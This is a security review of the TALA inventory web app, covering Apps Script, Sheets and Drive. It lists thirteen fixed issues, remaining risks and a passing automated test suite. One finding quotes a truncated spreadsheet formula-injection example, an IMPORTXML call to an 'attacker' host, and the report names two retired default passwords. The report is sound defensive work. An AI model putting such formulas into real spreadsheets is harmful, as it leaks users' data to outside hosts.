# TALA Security Review

**Date:** 11 December 2026 · **Scope:** `backend/Code.gs` (Apps Script), frontend (`index.html`, `assets/js/*`), deployment model (GitHub Pages + Apps Script + Google Sheets + Google Drive).

**Result:** 13 issues found and fixed. An automated attack test of **55 checks** passes (listed at the end).

---

## Issues found and fixed

| # | Severity | Issue | Fix |
|---|---|---|---|
| 1 | **Critical** | **Any logged-in user could download any Drive file of the TALA owner account.** The photo-loading action accepted any Drive file ID. | Photos are served only from TALA's own image folders, and only image files. Schools can open only their own school's photos (plus registry and branding images). |
| 2 | **Critical** | **Shared default school password (`TALA@2026`).** School IDs are public, so anyone could sign in to a school account that hadn't changed its password yet. | Every new or reset account gets its **own random one-time password**. Admins download them once as an Excel list to distribute. |
| 3 | **High** | **Known default Super Admin password (`ChangeMe@2026`).** | `setup()` now creates a **random** one-time password and shows it only in the Execution log. |
| 4 | **High** | **Spreadsheet formula injection.** Text such as `=IMPORTXML("https://attacker…", …)` typed into a title or remark would run as a live formula in the database Sheet and could leak data. | All text starting with `= + - @` is stored as plain text (leading apostrophe). CSV exports are protected the same way. |
| 5 | **High** | **"Must change password" was only enforced by the screen.** A user with a temporary password could call the server directly. | The server refuses all actions except changing the password until a new one is set. |
| 6 | **High** | **Sessions survived password resets, deactivation and role changes** (up to 6 hours). | Sessions are tracked per user and **revoked immediately** on reset, deactivation, role/school change, deletion, and on password change (other devices). |
| 7 | Medium | **Weak password hashing** (50 rounds of SHA-256). | 1,500 rounds with a per-user salt and constant-time comparison. Old hashes upgrade automatically at next sign-in. Passwords must have letters + numbers, can't contain the username, and can't be reused as-is. |
| 8 | Medium | **Super Admin could demote itself** and leave the system without a Super Admin. | Users can't change their own role. |
| 9 | Medium | **Uploads accepted any "image/*" type** (including SVG) and had no size limit. | Only JPG, PNG and WebP photos up to 5 MB are accepted. |
| 10 | Medium | **No Content Security Policy.** Any injected script could run and steal sessions. | Strict CSP: only TALA's files and named services may load; no inline scripts (inline code moved to files). |
| 11 | Medium | **CDN supply chain.** The five libraries loaded from a CDN without integrity checks. | **Subresource Integrity** hashes pin each file; the browser refuses a modified copy. (Verified against Leaflet's published hashes.) |
| 12 | Low | **Clickjacking.** The site could be shown inside another site's frame. | Frame-busting script: TALA refuses to display inside another site. |
| 13 | Low | Saved-result replay IDs weren't tied to the session; the public background endpoint read Drive on every call. | Request IDs are bound to the session. Backgrounds are cached server-side. |

Already sound (confirmed by the test): role checks on every server action, school data isolation, escaping of all user text in pages and reports (no stored XSS), login lockout after 5 failed attempts, the same error message for unknown users and wrong passwords, and unguessable 64-character session tokens.

## Remaining risks and recommendations (not code issues)

1. **Protect the owner Google account.** Everything runs as the account that deployed the script, so turn on **2-Step Verification** for it, and don't share the Sheet, the script or the image folder with anyone who doesn't need it.
2. **Never share the database Sheet** "with anyone who has the link". It holds password hashes and borrower names.
3. **Data Privacy Act (RA 10173).** Borrower and recipient fields may hold learners' names, who are minors. Prefer LRN, section or initials where possible, and keep photos free of people and personal information (TALA now reminds users of this). Consider registering TALA in the division's privacy inventory.
4. **Lockout can be triggered by others.** Someone who knows a School ID can lock that account for 10 minutes by entering wrong passwords. This is the usual trade-off against password guessing. An admin reset clears it immediately.
5. **Public endpoints use your quota.** Sign-in and the background image don't need a session, so an attacker could spam them to use up Apps Script quota. This is a limit of free hosting; the retry logic keeps normal users working through short bursts.
6. **Distribute one-time passwords privately** (e.g., per-school DepEd email). Delete the downloaded Excel list after use.
7. **Keep the library versions pinned.** If you upgrade a CDN library, its `integrity` hash in `index.html` must be updated too, or the page will refuse to load it.
8. **Back up the Sheet** regularly (File → Make a copy, or Google Takeout).

## Automated security test (55 checks, all passing)
Unauthenticated access is blocked. The forced password change is enforced server-side. Schools can't list, open, edit, create in, delete or dispose another school's items, and are blocked from 9 admin-only actions. Audit trails and transactions are limited to the user's own school. Drive files outside TALA can't be read, even by admins. One school can't open another's photos. SVG uploads are rejected. 4 formula-injection payloads are stored as plain text, and no live formulas exist in any sheet. Resets issue random passwords and kill old sessions. Super Admin can't demote itself. Admins are blocked from 6 Super Admin-only actions. Deactivation ends sessions immediately. Brute-force lockout works, with identical error messages. Hashes are in v2 format. Request-ID replay is blocked. Stored XSS payloads render as text across inventory, item details, registry, transactions, dashboard, audit trail and reports. There are no CSP violations in normal use. The page breaks out of foreign frames.
